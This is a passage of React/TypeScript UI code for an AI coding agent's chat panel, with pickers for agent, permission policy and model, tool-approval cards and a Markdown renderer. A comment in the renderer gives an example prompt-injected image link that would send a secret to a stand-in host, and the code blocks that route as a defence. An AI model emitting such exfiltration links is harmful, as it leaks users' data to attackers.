            className="shrink-0 rounded-[3px] p-0.5 text-neutral-500 hover:bg-neutral-200 hover:text-red-500 dark:hover:bg-neutral-800"
          >
            <X size={11} />
          </button>
        </div>
      ))}
      {held && queued.length > 0 && (
        <div className={`${row} justify-between text-[13px] text-neutral-500`}>
          <span>{t("Queue paused: the last turn was stopped or failed.")}</span>
          <button
            onClick={onSendNext}
            className="flex items-center gap-1 rounded-[3px] px-1.5 py-0.5 font-mono text-[12px] uppercase tracking-wider text-accent-600 hover:bg-accent-500/10 dark:text-accent-400"
          >
            <Play size={9} fill="currentColor" /> {t("Send next")}
          </button>
        </div>
      )}
    </div>
  );
}

/** Agent / permission policy / model pickers shown in the composer toolbar. */
/** Agent, permission mode and model pickers. `compact` (Code layout's
 *  narrow side panel) shows the mode as an icon only (its name is in the
 *  tooltip and the menu) so nothing wraps. */
function ComposerControls({ compact = false }: { compact?: boolean }) {
  const { sessions, activeSessionId, profiles } = useChat(
    useShallow((s) => ({ sessions: s.sessions, activeSessionId: s.activeSessionId, profiles: s.profiles })),
  );
  const providers = useProviders();
  const [menu, setMenu] = useState<"agent" | "policy" | "model" | null>(null);
  const toggle = (m: typeof menu) => setMenu((cur) => (cur === m ? null : m));

  const session = sessions.find((s) => s.id === activeSessionId) ?? null;
  const enabledProviders = providers.providers.filter((p) => p.enabled);
  const currentProfile = profiles.find((p) => p.id === session?.agent_profile_id);
  const currentPolicy = session?.policy_mode ?? currentProfile?.policy_mode ?? "safe";
  const policyMeta = POLICY_OPTIONS.find((o) => o.value === currentPolicy) ?? POLICY_OPTIONS[0];
  const modelLabel = session?.model_name ?? t("Select model");

  // Only one model to choose from (typically jenderal-model-flash for a
  // Cloud-only setup): select it for a chat that has no usable model yet.
  const choices = enabledProviders.flatMap((p) => providers.modelsOf(p.id).map((m) => ({ provider: p.id, model: m.name })));
  const onlyChoice = choices.length === 1 ? choices[0] : null;
  const hasUsableModel = choices.some((c) => c.provider === session?.provider_id && c.model === session?.model_name);
  useEffect(() => {
    if (session && onlyChoice && !hasUsableModel) {
      void useChat.getState().setModel(onlyChoice.provider, onlyChoice.model).catch(() => {});
    }
  }, [session?.id, onlyChoice?.provider, onlyChoice?.model, hasUsableModel]); // eslint-disable-line react-hooks/exhaustive-deps

  const chip =
    "flex min-w-0 items-center gap-1 whitespace-nowrap rounded-md px-1.5 py-1 text-[13px] text-neutral-600 hover:bg-neutral-100 dark:text-neutral-300 dark:hover:bg-neutral-800";

  return (
    <>
      <div className="relative shrink-0">
        <button className={chip} onClick={() => toggle("agent")} title={t("Agent profile")}>
          <Bot size={12} className="text-accent-600 dark:text-accent-400" />
          {currentProfile?.name ?? "Build"}
          <ChevronDown size={10} />
        </button>
        {menu === "agent" && (
          <Menu up onClose={() => setMenu(null)}>
            {profiles.map((p) => (
              <MenuItem
                key={p.id}
                title={p.built_in && BUILTIN_PURPOSE[p.id] ? t(BUILTIN_PURPOSE[p.id]) : undefined}
                active={p.id === session?.agent_profile_id}
                onClick={async () => {
                  await useChat.getState().setAgent(p.id);
                  setMenu(null);
                }}
              >
                {p.name}
                <span className="ml-auto text-[11px] uppercase text-neutral-500">{p.mode}</span>
              </MenuItem>
            ))}
          </Menu>
        )}
      </div>

      <div className="relative shrink-0">
        <button
          title={`${t(policyMeta.label)}: ${t(policyMeta.desc)}`}
          className={`${chip} ${currentPolicy === "yolo" ? "!text-amber-500" : ""}`}
          onClick={() => toggle("policy")}
        >
          {currentPolicy === "yolo" ? (
            <Zap size={12} className="text-amber-500" />
          ) : (
            <ShieldCheck size={12} className={currentPolicy === "balanced" ? "text-sky-400" : "text-emerald-500"} />
          )}
          {!compact && t(policyMeta.label)}
          <ChevronDown size={10} />
        </button>
        {menu === "policy" && (
          <Menu up wide onClose={() => setMenu(null)}>
            {POLICY_OPTIONS.map((o) => (
              <button
                key={o.value}
                onClick={async () => {
                  await useChat.getState().setPolicy(o.value);
                  setMenu(null);
                }}
                className={`flex w-full items-start gap-2 px-3 py-2 text-left hover:bg-neutral-100 dark:hover:bg-neutral-800 ${
                  o.value === currentPolicy ? "text-accent-600 dark:text-accent-400" : ""
                }`}
              >
                {o.value === "yolo" ? (
                  <Zap size={12} className="mt-0.5 shrink-0 text-amber-500" />
                ) : (
                  <ShieldCheck
                    size={12}
                    className={`mt-0.5 shrink-0 ${o.value === "balanced" ? "text-sky-400" : "text-emerald-500"}`}
                  />
                )}
                <span className="min-w-0">
                  <span className="flex items-center gap-1.5 text-xs font-medium">
                    {t(o.label)}
                    {o.value === currentPolicy && <span className="text-[11px] uppercase text-neutral-500">{t("active")}</span>}
                  </span>
                  <span className="mt-0.5 block text-[12px] leading-snug text-neutral-500">{t(o.desc)}</span>
                </span>
              </button>
            ))}
          </Menu>
        )}
      </div>

      <div className="relative min-w-0">
        <button className={`${chip} max-w-full`} onClick={() => toggle("model")} title={t("Model: {model}", { model: modelLabel })}>
          <Cpu size={12} className="shrink-0 text-accent-600 dark:text-accent-400" />
          <span className={`min-w-0 truncate ${compact ? "" : "max-w-36"}`}>{modelLabel}</span>
          <ChevronDown size={10} className="shrink-0" />
        </button>
        {menu === "model" && (
          <Menu up wide onClose={() => setMenu(null)}>
            {!enabledProviders.some((p) => p.id === CLOUD_PROVIDER_ID) && (
              <button
                className="flex w-full items-center gap-2 px-3 py-2 text-left text-[13px] hover:bg-neutral-100 dark:hover:bg-neutral-800"
                onClick={async () => {
                  setMenu(null);
                  try {
                    await signInToCloud();
                  } catch (e) {
                    if (String(e) !== "cancelled") useChat.setState({ lastError: String(e) });
                  }
                }}
              >
                <GoogleMark />
                <span>
                  <span className="block font-medium">{t("Sign in with Google")}</span>
                  <span className="block text-[12px] text-neutral-500">{t("Use {model} without an API key", { model: CLOUD_DEFAULT_MODEL })}</span>
                </span>
              </button>
            )}
            {enabledProviders.length === 0 && (
              <div className="px-3 py-2 text-[13px] text-neutral-500">
                {t("Or add your own API key in Provider Center.")}
              </div>
            )}
            {enabledProviders.map((p) => (
              <div key={p.id}>
                <div className="px-3 pb-1 pt-2 text-[11px] font-semibold uppercase tracking-wider text-neutral-500">
                  {p.name}
                </div>
                {providers.modelsOf(p.id).length === 0 && (
                  <div className="px-3 pb-1 text-[13px] text-neutral-500">
                    {t('No models. Click "Test & refresh" in Provider Center.')}
                  </div>
                )}
                {providers.modelsOf(p.id).map((m) => (
                  <MenuItem
                    key={m.id}
                    active={session?.provider_id === p.id && session?.model_name === m.name}
                    onClick={async () => {
                      await useChat.getState().setModel(p.id, m.name);
                      setMenu(null);
                    }}
                  >
                    {m.display_name}
                  </MenuItem>
                ))}
              </div>
            ))}
          </Menu>
        )}
      </div>
    </>
  );
}

/** Scroll container that follows new content while the user is pinned to
 *  the bottom. Uses a ResizeObserver so streaming text doesn't need to be
 *  threaded through React state to trigger scrolling. */
function ScrollFollow({
  children,
  busy,
  streaming,
}: {
  children: React.ReactNode;
  busy: boolean;
  streaming: boolean;
}) {
  const scrollRef = useRef<HTMLDivElement>(null);
  const contentRef = useRef<HTMLDivElement>(null);
  const pinnedRef = useRef(true);
  const [showJump, setShowJump] = useState(false);

  useEffect(() => {
    const el = scrollRef.current;
    const content = contentRef.current;
    if (!el || !content) return;
    const ro = new ResizeObserver(() => {
      if (pinnedRef.current) el.scrollTop = el.scrollHeight;
    });
    ro.observe(content);
    return () => ro.disconnect();
  }, []);

  const handleScroll = () => {
    const el = scrollRef.current;
    if (!el) return;
    const nearBottom = el.scrollHeight - el.scrollTop - el.clientHeight < 48;
    pinnedRef.current = nearBottom;
    setShowJump(!nearBottom && el.scrollHeight > el.clientHeight + 80);
  };

  const jumpToLatest = () => {
    pinnedRef.current = true;
    setShowJump(false);
    const el = scrollRef.current;
    el?.scrollTo({ top: el.scrollHeight, behavior: "smooth" });
  };

  return (
    <div className="relative min-h-0 flex-1">
      <div ref={scrollRef} onScroll={handleScroll} className="h-full overflow-y-auto overscroll-contain">
        <div ref={contentRef}>{children}</div>
      </div>
      {showJump && (
        <button
          onClick={jumpToLatest}
          title={t("Jump to latest")}
          className="absolute bottom-3 left-1/2 z-10 flex -translate-x-1/2 items-center gap-1.5 rounded-[4px] border border-neutral-300 bg-white/95 px-3 py-1.5 text-[13px] font-medium text-neutral-700 shadow-lg backdrop-blur transition-all hover:border-accent-400 hover:text-accent-500 dark:border-neutral-700 dark:bg-neutral-900/95 dark:text-neutral-200"
        >
          <ArrowDown size={11} />
          {busy ? t("Follow latest") : t("Jump to latest")}
          {streaming && (
            <span className="relative flex h-1.5 w-1.5">
              <span className="absolute inline-flex h-full w-full animate-ping rounded-full bg-accent-400 opacity-75" />
              <span className="relative inline-flex h-1.5 w-1.5 rounded-full bg-accent-500" />
            </span>
          )}
        </button>
      )}
    </div>
  );
}

function EmptyChat({
  full,
  onPick,
  disabled,
}: {
  full: boolean;
  onPick: (s: string) => void;
  disabled: boolean;
}) {
  return (
    <div className={`stagger ${full ? "mt-[10vh] max-w-3xl" : "mt-8"}`}>
      <div style={{ "--i": 0 } as React.CSSProperties} className="eyebrow mb-2 flex items-center gap-2">
        <span className="h-1.5 w-1.5 bg-accent-500" /> {t("Briefing")}
      </div>
      <div
        style={{ "--i": 1 } as React.CSSProperties}
        className={`font-display font-semibold leading-tight text-neutral-900 dark:text-neutral-50 ${full ? "text-[32px]" : "text-lg"}`}
      >
        {t("What's the objective?")}
      </div>
      <div style={{ "--i": 2 } as React.CSSProperties} className="mt-2 max-w-xl text-xs leading-relaxed text-neutral-500">
        {t(
          "The agent reads, searches and edits files in this project and runs commands. Anything risky goes through your permission policy first.",
        )}
      </div>
      <ol className="mt-6 border-t border-neutral-200 dark:border-neutral-800">
        {SUGGESTIONS.map((s, i) => (
          <li key={s} style={{ "--i": i + 3 } as React.CSSProperties}>
            <button
              disabled={disabled}
              onClick={() => onPick(t(s))}
              className="group flex w-full items-center gap-3 border-b border-neutral-200 py-2.5 text-left text-xs text-neutral-700 transition-colors hover:text-neutral-950 disabled:opacity-50 dark:border-neutral-800 dark:text-neutral-300 dark:hover:text-white"
            >
              <span className="font-mono text-[12px] text-neutral-400 group-hover:text-accent-500">
                {String(i + 1).padStart(2, "0")}
              </span>
              <span className="flex-1">{t(s)}</span>
              <CornerDownLeft size={12} className="text-neutral-300 opacity-0 transition-opacity group-hover:opacity-100 dark:text-neutral-600" />
            </button>
          </li>
        ))}
      </ol>
    </div>
  );
}

type TimelineItem =
  | { kind: "message"; id: string; message: MessageRecord }
  | { kind: "tools"; id: string; runs: ToolRunRecord[]; approvals: ApprovalRecord[] };

function buildTimeline(
  messages: MessageRecord[],
  toolRuns: ToolRunRecord[],
  approvals: ApprovalRecord[],
): TimelineItem[] {
  const runsByMessage = new Map<string, ToolRunRecord[]>();
  const orphanRuns: ToolRunRecord[] = [];
  for (const r of toolRuns) {
    if (!r.message_id) {
      orphanRuns.push(r);
      continue;
    }
    const list = runsByMessage.get(r.message_id);
    if (list) list.push(r);
    else runsByMessage.set(r.message_id, [r]);
  }
  const pending = approvals.filter((a) => a.status === "pending");
  const placed = new Set<string>();
  const approvalsFor = (runs: ToolRunRecord[]) => {
    const ids = new Set(runs.map((r) => r.id));
    const found = pending.filter((a) => ids.has(a.tool_run_id));
    for (const a of found) placed.add(a.id);
    return found;
  };

  const items: TimelineItem[] = [];
  for (const m of messages) {
    if (m.role === "system" || m.role === "tool") continue;
    items.push({ kind: "message", id: m.id, message: m });
    const runs = m.role === "assistant" ? runsByMessage.get(m.id) : undefined;
    if (runs?.length) items.push({ kind: "tools", id: `tools-${m.id}`, runs, approvals: approvalsFor(runs) });
  }
  // Runs/approvals not (yet) attached to a persisted message must still be
  // visible — an approval the user cannot see would stall the agent.
  const unplaced = pending.filter((a) => !placed.has(a.id));
  if (orphanRuns.length || unplaced.length) {
    items.push({ kind: "tools", id: "tools-orphan", runs: orphanRuns, approvals: unplaced });
  }
  return items;
}

const ToolGroup = memo(function ToolGroup({
  runs,
  approvals,
  full,
  onOpenPath,
  onOpenDiff,
}: {
  runs: ToolRunRecord[];
  approvals: ApprovalRecord[];
  full: boolean;
  onOpenPath: (p: string) => void;
  onOpenDiff: (key: string, title: string, diff: string) => void;
}) {
  const active = runs.some((r) => r.status === "running" || r.status === "pending" || r.status === "awaiting_approval");
  const [expanded, setExpanded] = useState(false);
  const collapsible = runs.length > 3 && !active && approvals.length === 0;
  const failed = runs.filter((r) => r.status === "error" || r.status === "denied").length;
  const approvalsByRun = (id: string) => approvals.filter((a) => a.tool_run_id === id);
  const looseApprovals = approvals.filter((a) => !runs.some((r) => r.id === a.tool_run_id));

  return (
    <div className={full ? "mb-4" : "mb-3"}>
      {collapsible && !expanded ? (
        <button
          onClick={() => setExpanded(true)}
          className="flex w-full items-center gap-2 rounded-md border border-neutral-200 px-2.5 py-1.5 text-left text-[13px] text-neutral-500 hover:bg-neutral-100 dark:border-neutral-800 dark:hover:bg-neutral-800/50"
        >
          <Wrench size={12} />
          <span className="font-medium text-neutral-700 dark:text-neutral-300">{tn(runs.length, "Used {n} tool", "Used {n} tools")}</span>
          {failed > 0 && <Badge tone="amber">{t("{n} failed/denied", { n: failed })}</Badge>}
          <ChevronRight size={12} className="ml-auto" />
        </button>
      ) : (
        <>
          {collapsible && (
            <button
              onClick={() => setExpanded(false)}
              className="mb-1 flex items-center gap-1 text-[12px] text-neutral-500 hover:text-neutral-300"
            >
              <ChevronDown size={11} /> {tn(runs.length, "Hide {n} tool call", "Hide {n} tool calls")}
            </button>
          )}
          {runs.map((r) => (
            <div key={r.id}>
              <ToolRunCard run={r} onOpenPath={onOpenPath} onOpenDiff={onOpenDiff} />
              {approvalsByRun(r.id).map((a) => (
                <ApprovalCard key={a.id} approval={a} onOpenDiff={onOpenDiff} />
              ))}
            </div>
          ))}
        </>
      )}
      {looseApprovals.map((a) => (
        <ApprovalCard key={a.id} approval={a} onOpenDiff={onOpenDiff} />
      ))}
    </div>
  );
});

/** A turn that stopped early (step limit or a stuck tool loop). */
function PausedNotice({
  text,
  canContinue,
  onContinue,
}: {
  text: string;
  canContinue: boolean;
  onContinue: () => void;
}) {
  return (
    <div className="mb-4 flex items-start gap-2.5 rounded-md border border-amber-500/30 bg-amber-500/5 px-3 py-2.5">
      <Pause size={14} className="mt-0.5 shrink-0 text-amber-500" />
      <div className="min-w-0 flex-1 text-xs">
        <div className="font-semibold text-amber-600 dark:text-amber-400">{t("Agent paused")}</div>
        <div className="md mt-0.5 text-neutral-600 dark:text-neutral-300">
          <ReactMarkdown remarkPlugins={[remarkGfm]}>{text}</ReactMarkdown>
        </div>
      </div>
      {canContinue && (
        <button
          onClick={onContinue}
          className="flex shrink-0 items-center gap-1 rounded-md bg-amber-500 px-2.5 py-1 text-[13px] font-medium text-white hover:bg-amber-400"
        >
          <Play size={11} fill="currentColor" /> {t("Continue")}
        </button>
      )}
    </div>
  );
}

/** Subscribes to the streaming text on its own so the rest of the panel does
 *  not re-render for every token. */
function StreamingBubble({ full }: { full: boolean }) {
  const text = useChat((s) => s.streaming?.text ?? null);
  const reasoning = useChat((s) => s.streaming?.reasoning ?? "");
  if (text === null) return null;
  return (
    <div className={full ? "mb-5" : "mb-3"}>
      <AssistantLabel live />
      <div className={full ? "" : "border-l border-neutral-200 pl-3 dark:border-neutral-800"}>
        {reasoning && <ThinkingBlock text={reasoning} live={!text} />}
        {(text || !reasoning) && (
          <div className="md">
            <Markdown content={text} />
            <span className="ml-0.5 inline-block h-[1.05em] w-[0.55em] animate-pulse bg-accent-400 align-[-0.15em]" />
          </div>
        )}
      </div>
    </div>
  );
}

/** Model reasoning: open and following the tail while the model is still
 *  thinking, otherwise a collapsed toggle. */
function ThinkingBlock({ text, live = false }: { text: string; live?: boolean }) {
  const [open, setOpen] = useState(false);
  const bodyRef = useRef<HTMLDivElement>(null);
  const expanded = live || open;
  useLayoutEffect(() => {
    if (live && bodyRef.current) bodyRef.current.scrollTop = bodyRef.current.scrollHeight;
  }, [live, text]);
  return (
    <div className="mb-2">
      <button
        type="button"
        onClick={() => setOpen((o) => !o)}
        disabled={live}
        className="eyebrow flex items-center gap-1 !text-neutral-500 hover:!text-neutral-700 disabled:cursor-default dark:hover:!text-neutral-300"
      >
        {expanded ? <ChevronDown size={11} /> : <ChevronRight size={11} />}
        {live ? t("Thinking…") : t("Thinking")}
      </button>
      {expanded && (
        <div
          ref={bodyRef}
          className={`mt-1 whitespace-pre-wrap break-words border-l border-neutral-200 pl-3 font-mono text-[13px] leading-relaxed text-neutral-500 dark:border-neutral-800 ${
            live ? "max-h-40 overflow-y-auto" : ""
          }`}
        >
          {text}
        </div>
      )}
    </div>
  );
}

function AssistantLabel({ children, live }: { children?: React.ReactNode; live?: boolean }) {
  return (
    <div className="eyebrow mb-1.5 flex items-center gap-2 !text-neutral-500">
      <span className={`h-1.5 w-1.5 bg-accent-500 ${live ? "animate-pulse" : ""}`} />
      <span className="text-accent-600 dark:text-accent-400">{t("Agent")}</span>
      {children}
    </div>
  );
}

const MessageBubble = memo(function MessageBubble({
  message,
  full,
  onOpenFile,
}: {
  message: MessageRecord;
  full: boolean;
  onOpenFile: (path: string) => void;
}) {
  const time = new Date(message.created_at).toLocaleTimeString([], { hour: "2-digit", minute: "2-digit" });
  if (message.role === "user" && message.content.startsWith(COMPACTION_MARKER)) {
    return <SummaryCard content={message.content.slice(COMPACTION_MARKER.length).trim()} full={full} />;
  }
  const skillUse = message.role === "user" ? parseSkillInvocation(message.content) : null;
  const userText = splitAttachments(message.content);
  if (message.role === "user") {
    return (
      <div className={`group flex animate-rise flex-col ${full ? "mb-6 items-end" : "mb-4"}`}>
        <div className="eyebrow mb-1.5 flex items-center gap-2">
          {t("You")} <span className="tracking-normal normal-case opacity-0 transition-opacity group-hover:opacity-100">{time}</span>
        </div>
        <div
          className={`whitespace-pre-wrap break-words rounded-[5px] border border-neutral-200 bg-white px-3 py-2 text-neutral-800 dark:border-neutral-800 dark:bg-neutral-900 dark:text-neutral-100 ${
            full ? "max-w-[80%] text-[15px]" : "w-full text-xs"
          }`}
        >
          {skillUse ? (
            <>
              <span className="mr-1.5 rounded-[3px] bg-accent-500/15 px-1 py-px font-mono text-[13px] text-accent-700 dark:text-accent-300">
                /{skillUse.name}
              </span>
              {skillUse.request}
            </>
          ) : (
            userText.text
          )}
          {(message.images?.length ?? 0) > 0 && <MessageImages images={message.images!} />}
          {userText.files.length > 0 && (
            <div className="mt-2 flex flex-wrap gap-1 whitespace-normal">
              {userText.files.map((f) => (
                <button
                  key={f}
                  title={t("Attached: {file}", { file: f })}
                  onClick={() => onOpenFile(f)}
                  className="inline-flex max-w-full items-center gap-1 rounded-[3px] bg-accent-500/10 px-1.5 py-0.5 font-mono text-[12px] text-accent-700 hover:bg-accent-500/20 dark:text-accent-300"
                >
                  <Paperclip size={9} className="shrink-0" />
                  <span className="truncate">{f}</span>
                </button>
              ))}
            </div>
          )}
        </div>
      </div>
    );
  }
  return (
    <div className={`group animate-rise ${full ? "mb-6" : "mb-4"}`}>
      <AssistantLabel>
        {message.tool_calls.length > 0 && <Badge tone="accent">{tn(message.tool_calls.length, "{n} tool call", "{n} tool calls")}</Badge>}
        <span className="ml-auto flex items-center gap-1 tracking-normal normal-case text-neutral-400 opacity-0 transition-opacity group-hover:opacity-100">
          {message.content && <CopyButton text={message.content} />}
          {time}
        </span>
      </AssistantLabel>
      <div className={full ? "" : "border-l border-neutral-200 pl-3 dark:border-neutral-800"}>
        {message.reasoning && <ThinkingBlock text={message.reasoning} />}
        {message.content ? (
          <Markdown content={message.content} onOpenFile={onOpenFile} />
        ) : (
          !message.reasoning && <span className="text-xs text-neutral-500">{t("(tool calls only)")}</span>
        )}
      </div>
    </div>
  );
});

/** A user message sent as `/skill ...` is stored with the skill's
 *  instructions attached (see `skills::expand_slash_command`); show only the
 *  command and the request. */
/** Images of a user message; click one to see it full size. */
function MessageImages({ images }: { images: ImageAttachment[] }) {
  const [open, setOpen] = useState<number | null>(null);
  return (
    <div className="mt-2 whitespace-normal">
      <div className="flex flex-wrap gap-1.5">
        {images.map((img, i) => (
          <button key={i} onClick={() => setOpen(open === i ? null : i)} title={t("Show full size")}>
            <img
              src={imageUrl(img)}
              alt={t("Image {n}", { n: i + 1 })}
              className={`h-24 max-w-48 rounded-[4px] border object-cover ${
                open === i ? "border-accent-500" : "border-neutral-200 dark:border-neutral-700"
              }`}
            />
          </button>
        ))}
      </div>
      {open !== null && images[open] && (
        <img
          src={imageUrl(images[open])}
          alt={t("Image {n}", { n: open + 1 })}
          onClick={() => setOpen(null)}
          className="mt-1.5 max-h-[70vh] max-w-full cursor-zoom-out rounded-[4px] border border-neutral-200 dark:border-neutral-700"
        />
      )}
    </div>
  );
}

/** Header `context::pack_attachments` puts before attached file contents. */
const ATTACHED_MARKER = "\n\n--- Attached files ---";

/** A user message's own text and the names of the files attached to it
 *  (their contents went to the model; the chat shows just the names). */
function splitAttachments(content: string): { text: string; files: string[] } {
  const at = content.indexOf(ATTACHED_MARKER);
  if (at < 0) return { text: content, files: [] };
  const files = [...content.slice(at).matchAll(/\n\n`([^`\n]+)`:(?:\n| could not be read)/g)].map((m) => m[1]);
  return { text: content.slice(0, at), files };
}

function parseSkillInvocation(content: string): { name: string; request: string } | null {
  const m = /^<skill name="([^"]+)"/.exec(content);
  if (!m) return null;
  const marker = "Follow its instructions for this request:\n";
  const at = content.indexOf(marker);
  if (at < 0) return null;
  const request = content.slice(at + marker.length).split(ATTACHED_MARKER)[0];
  return { name: m[1], request: request.startsWith("(no further details given") ? "" : request };
}

/** `/` at the start of the composer lists the enabled skills; picking one
 *  inserts `/name `. Returns the popup and a key handler for the textarea
 *  (true when it handled the key). */
function useSlashMenu(input: string, setInput: (v: string) => void) {
  const skills = useSkills((s) => s.skills);
  const [index, setIndex] = useState(0);
  const [dismissed, setDismissed] = useState<string | null>(null);
  const query = /^\/([^\s]*)$/.exec(input)?.[1];
  useEffect(() => {
    if (query !== undefined && skills === null) void useSkills.getState().load();
  }, [query, skills]);
  const matches = useMemo(() => {
    if (query === undefined || !skills) return [];
    const q = query.toLowerCase();
    return skills
      .filter((s) => s.enabled && s.name.toLowerCase().includes(q))
      .sort((a, b) => Number(!a.name.toLowerCase().startsWith(q)) - Number(!b.name.toLowerCase().startsWith(q)))
      .slice(0, 8);
  }, [query, skills]);
  useEffect(() => setIndex(0), [query]);
  const open = matches.length > 0 && dismissed !== input;
  const pick = (name: string) => setInput(`/${name} `);

  const onKeyDown = (e: React.KeyboardEvent) => {
    if (!open) return false;
    if (e.key === "ArrowDown" || e.key === "ArrowUp") {
      e.preventDefault();
      setIndex((i) => (i + (e.key === "ArrowDown" ? 1 : matches.length - 1)) % matches.length);
      return true;
    }
    if (e.key === "Enter" || e.key === "Tab") {
      e.preventDefault();
      pick(matches[index].name);
      return true;
    }
    if (e.key === "Escape") {
      setDismissed(input);
      return true;
    }
    return false;
  };

  const menu = open ? (
    <div className="animate-rise absolute bottom-full left-0 z-20 mb-1 w-full max-w-md overflow-hidden rounded-[6px] border border-neutral-200 bg-white shadow-lg dark:border-neutral-800 dark:bg-neutral-900">
      <div className="eyebrow border-b border-neutral-200 px-2.5 py-1.5 dark:border-neutral-800">{t("Skills")}</div>
      {matches.map((s, i) => (
        <button
          key={s.name}
          type="button"
          onMouseDown={(e) => {
            e.preventDefault();
            pick(s.name);
          }}
          onMouseEnter={() => setIndex(i)}
          className={`block w-full px-2.5 py-1.5 text-left ${i === index ? "bg-accent-500/10" : ""}`}
        >
          <div className="font-mono text-[13.5px] text-neutral-900 dark:text-neutral-100">/{s.name}</div>
          <div className="truncate text-[12.5px] text-neutral-500">{s.description}</div>
        </button>
      ))}
    </div>
  ) : null;

  return { menu, onKeyDown };
}

/** `@` file mentions: typing `@query` lists matching project files; picking
 *  one writes `@path` and attaches the file (its content goes with the
 *  message, see `context::pack_attachments`). */
function useMentionMenu(
  input: string,
  setInput: (v: string) => void,
  textareaRef: React.RefObject<HTMLTextAreaElement | null>,
  onPick: (path: string) => void,
) {
  const [files, setFiles] = useState<string[]>([]);
  const [index, setIndex] = useState(0);
  const [dismissed, setDismissed] = useState<string | null>(null);
  const caret = textareaRef.current?.selectionStart ?? input.length;
  const match = /(^|\s)@([^\s@]*)$/.exec(input.slice(0, caret));
  const query = match?.[2];

  useEffect(() => {
    if (query === undefined) return setFiles([]);
    let stale = false;
    const t = setTimeout(() => {
      api
        .fsFindFiles(query)
        .then((found) => !stale && setFiles(found.slice(0, 10)))
        .catch(() => !stale && setFiles([]));
    }, 80);
    return () => {
      stale = true;
      clearTimeout(t);
    };
  }, [query]);
  useEffect(() => setIndex(0), [query]);

  const open = query !== undefined && files.length > 0 && dismissed !== input;
  const pick = (path: string) => {
    if (query === undefined) return;
    const start = caret - query.length - 1;
    const next = `${input.slice(0, start)}@${path} ${input.slice(caret)}`;
    setInput(next);
    onPick(path);
    const pos = start + path.length + 2;
    requestAnimationFrame(() => textareaRef.current?.setSelectionRange(pos, pos));
  };

  const onKeyDown = (e: React.KeyboardEvent) => {
    if (!open) return false;
    if (e.key === "ArrowDown" || e.key === "ArrowUp") {
      e.preventDefault();
      setIndex((i) => (i + (e.key === "ArrowDown" ? 1 : files.length - 1)) % files.length);
      return true;
    }
    if (e.key === "Enter" || e.key === "Tab") {
      e.preventDefault();
      pick(files[index]);
      return true;
    }
    if (e.key === "Escape") {
      setDismissed(input);
      return true;
    }
    return false;
  };

  const menu = open ? (
    <div className="animate-rise absolute bottom-full left-0 z-20 mb-1 w-full max-w-lg overflow-hidden rounded-[6px] border border-neutral-200 bg-white shadow-lg dark:border-neutral-800 dark:bg-neutral-900">
      <div className="eyebrow border-b border-neutral-200 px-2.5 py-1.5 dark:border-neutral-800">{t("Attach file")}</div>
      {files.map((f, i) => {
        const slash = f.lastIndexOf("/");
        return (
          <button
            key={f}
            type="button"
            onMouseDown={(e) => {
              e.preventDefault();
              pick(f);
            }}
            onMouseEnter={() => setIndex(i)}
            className={`flex w-full items-baseline gap-2 px-2.5 py-1 text-left ${i === index ? "bg-accent-500/10" : ""}`}
          >
            <span className="shrink-0 font-mono text-[13.5px] text-neutral-900 dark:text-neutral-100">{f.slice(slash + 1)}</span>
            <span className="min-w-0 truncate font-mono text-[12.5px] text-neutral-500">{slash > 0 ? f.slice(0, slash) : ""}</span>
          </button>
        );
      })}
    </div>
  ) : null;

  return { menu, onKeyDown };
}

/** Earlier turns were summarized to free context; the summary replaces them
 *  for the model (they stay visible above). */
function SummaryCard({ content, full }: { content: string; full: boolean }) {
  const [open, setOpen] = useState(false);
  return (
    <div className={`animate-rise rounded-[5px] border border-dashed border-neutral-300 dark:border-neutral-700 ${full ? "mb-6" : "mb-4"}`}>
      <button
        type="button"
        onClick={() => setOpen((o) => !o)}
        className="flex w-full items-center gap-1.5 px-3 py-2 text-left"
      >
        {open ? <ChevronDown size={12} /> : <ChevronRight size={12} />}
        <span className="eyebrow">{t("Earlier conversation summarized")}</span>
        <span className="ml-auto text-[12.5px] text-neutral-500">{t("the agent continues from this summary")}</span>
      </button>
      {open && (
        <div className="md border-t border-neutral-200 px-3 py-2 dark:border-neutral-800">
          <Markdown content={content} />
        </div>
      )}
    </div>
  );
}

function CopyButton({ text }: { text: string }) {
  const [copied, setCopied] = useState(false);
  return (
    <button
      title={t("Copy")}
      className="rounded p-0.5 hover:bg-neutral-200 dark:hover:bg-neutral-800"
      onClick={() => {
        void navigator.clipboard.writeText(text).then(() => {
          setCopied(true);
          setTimeout(() => setCopied(false), 1200);
        });
      }}
    >
      {copied ? <Check size={11} /> : <Copy size={11} />}
    </button>
  );
}

const Markdown = memo(function Markdown({
  content,
  onOpenFile,
}: {
  content: string;
  onOpenFile?: (path: string) => void;
}) {
  const components = useMemo<Components>(
    () => ({
      // Model output is untrusted. Never let it navigate the webview, and
      // never auto-load remote images (a prompt-injected `![](https://x/?q=secret)`
      // would exfiltrate data without a click).
      a({ href, children }) {
        return (
          <a
            href={href}
            title={href ? t("{url}: click to copy link", { url: href }) : undefined}
            onClick={(e) => {
              e.preventDefault();
              if (href) void navigator.clipboard.writeText(href);
            }}
          >
            {children}
          </a>
        );
      },
      img({ src, alt }) {
        return (
          <span className="rounded bg-neutral-200/70 px-1 text-[13px] text-neutral-500 dark:bg-neutral-800" title={typeof src === "string" ? src : undefined}>
            [{t("image")}: {alt || t("blocked")}]
          </span>
        );
      },
      code({ className, children, ...props }) {
        const isBlock = /language-/.test(className ?? "");
        if (!isBlock && onOpenFile) {
          const text = String(children);
          // Render inline paths as clickable links to the editor.
          if (/^[\w./-]+\.[A-Za-z0-9]{1,5}$/.test(text) && text.includes("/") && !text.includes("..")) {
            return (
              <code className="cursor-pointer hover:underline" onClick={() => onOpenFile(text)} title={t("Open {file}", { file: text })} {...props}>
                {children}
              </code>
            );
          }
        }
        return (
          <code className={className} {...props}>
            {children}
          </code>
        );
      },
    }),
    [onOpenFile],
  );
  return (
    <div className="md">
      <ReactMarkdown remarkPlugins={[remarkGfm]} components={components}>
        {content}
      </ReactMarkdown>
    </div>
  );
});

function Menu({
  children,
  onClose,
  wide,
  up,
  align = "left",
}: {
  children: React.ReactNode;
  onClose: () => void;
  wide?: boolean;
  up?: boolean;
  align?: "left" | "right";
}) {
  useEffect(() => {
    const onKey = (e: KeyboardEvent) => e.key === "Escape" && onClose();
    window.addEventListener("keydown", onKey);
    return () => window.removeEventListener("keydown", onKey);
  }, [onClose]);
  return (
    <>
      <div className="fixed inset-0 z-30" onClick={onClose} />
      <div
        className={`absolute z-40 ${up ? "bottom-full mb-1" : "top-full mt-1"} ${align === "right" ? "right-0" : "left-0"} ${
          wide ? "w-72" : "w-48"
